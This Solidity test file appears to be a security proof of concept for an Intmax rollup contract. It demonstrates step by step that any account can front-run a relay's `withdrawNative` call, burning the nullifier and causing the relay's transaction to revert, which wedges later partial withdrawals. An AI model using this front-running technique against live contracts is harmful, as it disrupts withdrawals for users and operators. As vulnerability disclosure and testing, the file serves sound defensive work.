// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {FixtureLib} from "../script/FixtureLib.sol";
import {WithdrawNativeE2EBase} from "./WithdrawNativeE2EBase.sol";

/// @title Permissionless `withdrawNative` front-run PoC (real rollup + real withdrawal proof)
/// @notice Drives the full fixture lifecycle against the unmodified `IntmaxRollup`, then shows
///         that any zero-balance EOA can submit the relay's exact `withdrawNative` calldata first:
///         the transaction succeeds and consumes the leaf nullifier, so the relay's identical
///         transaction reverts with `WithdrawalNullifierUsed`. `withdrawNative` never binds
///         `msg.sender`; the off-chain `PartialWithdrawalPayoutStore` treats that reverted relay
///         receipt (or an already-used nullifier with no local broadcast intent) as a permanent
///         failure, wedging all subsequent partial withdrawals on the channel.
contract PwFinalizePermissionlessFrontrunWedgesChannelBurnsTest is WithdrawNativeE2EBase {
    function test_permissionlessWithdrawNative_frontrun_burnsRelayNullifier() public {
        if (!fixturesReady) {
            vm.skip(true);
            return;
        }
        _runLifecycleThroughFinalize();

        (IntmaxRollup.Withdrawal[] memory ws, address prover) = _parsePayout();
        bytes memory wproof = FixtureLib.parseCompactProofV2(_withdrawalMleJson());

        address recipient = ws[0].recipient;
        uint256 amount = ws[0].amount;
        bytes32 nullifier = ws[0].nullifier;
        uint256 escrowBefore = rollup.totalEscrowed();

        address observer = makeAddr("mempoolObserver");
        address relay = makeAddr("intendedRelay");
        assertEq(observer.balance, 0, "observer needs no capital, only gas");
        assertFalse(rollup.withdrawalNullifierUsed(nullifier), "nullifier unused before front-run");

        // Attacker copies the relay's pending calldata from the public mempool and submits the
        // exact same arguments from its own EOA. `withdrawNative` has no msg.sender binding.
        vm.prank(observer);
        rollup.withdrawNative(ws, prover, wproof);

        assertTrue(rollup.withdrawalNullifierUsed(nullifier), "front-run consumes the leaf nullifier");
        assertEq(rollup.pendingWithdrawals(recipient), amount, "recipient credited by the front-run tx");
        assertEq(rollup.totalEscrowed(), escrowBefore - amount, "escrow debited exactly once");

        // The relay's identical transaction now reverts (receipt.success == false), which the
        // off-chain `validate_payout_confirmation` rejects permanently.
        vm.prank(relay);
        vm.expectRevert(IntmaxRollup.WithdrawalNullifierUsed.selector);
        rollup.withdrawNative(ws, prover, wproof);

        assertEq(rollup.pendingWithdrawals(recipient), amount, "no second credit after revert");
        assertEq(rollup.totalEscrowed(), escrowBefore - amount, "escrow unchanged by reverted relay tx");
        emit log_named_uint("credited amount", amount);
        emit log_string(
            "POC: zero-balance observer front-ran withdrawNative; relay tx reverts WithdrawalNullifierUsed"
        );
    }
}
